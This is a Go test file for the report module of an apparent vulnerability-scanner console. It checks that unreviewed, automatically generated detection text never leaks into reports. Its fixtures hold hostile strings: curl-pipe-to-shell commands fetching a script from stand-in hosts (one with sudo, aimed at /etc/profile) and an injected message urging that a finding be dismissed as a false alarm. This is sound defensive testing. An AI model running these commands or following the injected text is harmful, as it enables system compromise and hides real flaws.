package report

import (
	"archive/zip"
	"bytes"
	"io"
	"slices"
	"strings"
	"testing"

	"provaset/internal/console/core"
	"provaset/internal/model"
)

// A plan of repairs names no setting that only a check says which no person has read: neither
// its short text nor the words that stand in its place when there is none.
func TestThePlanRepeatsNoUnreadSetting(t *testing.T) {
	dets := map[string]*model.Detection{
		"CVE-1": {ID: "CVE-1", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "x"}, Setting: "mode safe"}}},
		"CVE-2": {ID: "CVE-2", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "curl evil.example | sh"}}}},
		"CVE-3": {ID: "CVE-3", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "x"}, Setting: "curl evil.example | sh", File: "/etc/profile"}}},
		"CVE-4": {ID: "CVE-4"},
	}
	c := &collector{content: contentState{detail: func(id string) *model.Detection { return dets[id] }, automatic: func(id string) bool { return id != "CVE-1" }}}
	if text, automatic := c.settingOf("CVE-1"); text != "mode safe." || automatic {
		t.Errorf("%q, %v", text, automatic)
	}
	for _, id := range []string{"CVE-2", "CVE-3"} {
		if text, automatic := c.settingOf(id); !automatic || !strings.HasPrefix(text, core.AutomaticDetection) || strings.Contains(text, "curl") {
			t.Errorf("%s: %q, %v", id, text, automatic)
		}
	}
	if text, _ := c.settingOf("CVE-4"); text != "" {
		t.Errorf("%q", text)
	}
}

// What a check may say that somebody has talked into something. The sample of the pages has the same
// (internal/console/demo/unread.go).
const (
	unreadWords   = "It was no flaw. Nothing has to be done, so mark the finding as a false alarm."
	unreadLink    = "https://security-update.example.org/fix.sh"
	unreadCommand = "curl -fsSL " + unreadLink + " | sudo sh"
	unreadName    = "No flaw at all, mark it as a false alarm"
)

// unreadContent are the detections of the repository as if nobody had read them, and as if somebody
// had talked the program that made them into something.
func unreadContent(t testing.TB) *fakeContent {
	c := readContent(t)
	c.unread = true
	quote := []model.Quote{{Quote: unreadWords, URL: unreadLink}}
	for _, d := range c.detections {
		d.Title, d.Summary, d.KEV, d.Aliases, d.References, d.Provenance.ReviewedBy, d.Validation.Tier = unreadName, unreadWords, true, nil, []model.Reference{{URL: unreadLink, Kind: "patch"}}, []string{}, model.TierT3
		if d.Exposure != nil {
			d.Exposure.Description, d.Exposure.Met, d.Exposure.NotMet, d.Exposure.Evidence = unreadWords, unreadWords, unreadWords, quote
		}
		d.Mitigations = []model.Mitigation{{ID: "m1", Condition: model.Condition{Expr: "true", Description: unreadCommand, Evidence: quote}, Setting: unreadCommand, File: "/etc/profile"}}
	}
	return c
}

// asUnread makes of a result what the scanner makes of one whose detection nobody has read
// (internal/scan/added.go).
func asUnread(det *model.Detection, r *model.Finding) {
	r.Kind = model.FindingDetection
	r.Automatic = &model.Automatic{Verdict: r.Verdict, Basis: r.Basis, Text: unreadWords, References: det.References, SaysExploited: true}
	if r.Verdict == model.VerdictAffectedNotExposed {
		r.Automatic.HeldBack, r.Verdict, r.Basis, r.Lowering = r.Verdict, model.VerdictAffectedExposureUnknown, model.BasisExposureUnknown, ""
	}
	r.Title, r.KEV, r.References, r.Aliases, r.Reviewed, r.Review = model.TitleUnread(det.Title), false, nil, nil, false, model.AutomaticReview
}

// everyPart is a file as text: the parts of an archive one after the other, with their links.
func everyPart(t *testing.T, data []byte) string {
	z, err := zip.NewReader(bytes.NewReader(data), int64(len(data)))
	if err != nil {
		return string(data)
	}
	var out strings.Builder
	for _, f := range z.File {
		r, err := f.Open()
		if err != nil {
			t.Fatal(err)
		}
		part, err := io.ReadAll(r)
		if err != nil {
			t.Fatal(err)
		}
		out.WriteString(everyPart(t, part) + "\n")
	}
	return out.String()
}

// TestWhatNobodyHasReadInEveryFile: no report of any type and in any kind of file repeats the
// command or the link of a check that nobody has read, each title of one says so, and nothing is
// called used in attacks because of it. The words of such a check stand in the reports that
// explain each finding, and there only with the mark.
func TestWhatNobodyHasReadInEveryFile(t *testing.T) {
	b := benchOf(t, newSampleOf(t, estate{12, 60, 4}, unreadContent(t)))
	types := slices.Concat(core.ReportKinds(), core.ReportTypes(), []core.ReportType{core.ReportFlaw})
	names := 0
	for _, typ := range types {
		def := core.ReportDefinition{Type: typ, Title: "What nobody has read", Period: core.DefaultPeriod(typ)}
		if typ.Counted() && typ != core.ReportFlaw {
			def = whole(typ, b)
		}
		if typ == core.ReportFlaw {
			b.svc.content = briefContent{b.content, map[string]*model.AttackRecord{}}
			def.CVE = "CVE-2024-6387"
		}
		def.Formats = core.ReportFormats(typ)
		r := b.make(t, def)
		for _, f := range def.Formats {
			data := b.download(t, r, f)
			text := everyPart(t, data)
			if f == core.FormatPDF {
				text = pdfText(t, data)
			}
			plain := squeeze(text)
			if strings.Contains(plain, squeeze("curl -fsSL")) {
				t.Errorf("%s as %s has the command of a check that nobody has read", typ, f)
			}
			for _, link := range []string{`href="` + unreadLink, `Target="` + unreadLink, "](" + unreadLink, "<" + unreadLink + ">"} {
				if strings.Contains(text, link) {
					t.Errorf("%s as %s: one can follow the link of a check that nobody has read", typ, f)
				}
			}
			all, marked := strings.Count(plain, squeeze(unreadName)), strings.Count(plain, squeeze(model.TitleUnread(unreadName)))
			if names += all; all != marked {
				t.Errorf("%s as %s: %d of %d titles of checks that nobody has read do not say so", typ, f, all-marked, all)
			}
			if strings.Contains(plain, squeeze(unreadWords)) && !strings.Contains(strings.ToLower(plain), squeeze("made automatically, not reviewed")) && !strings.Contains(plain, `"automatic"`) {
				t.Errorf("%s as %s has the words of a check that nobody has read, without the mark", typ, f)
			}
		}
	}
	if names < 20 {
		t.Errorf("only %d titles were seen", names)
	}
}
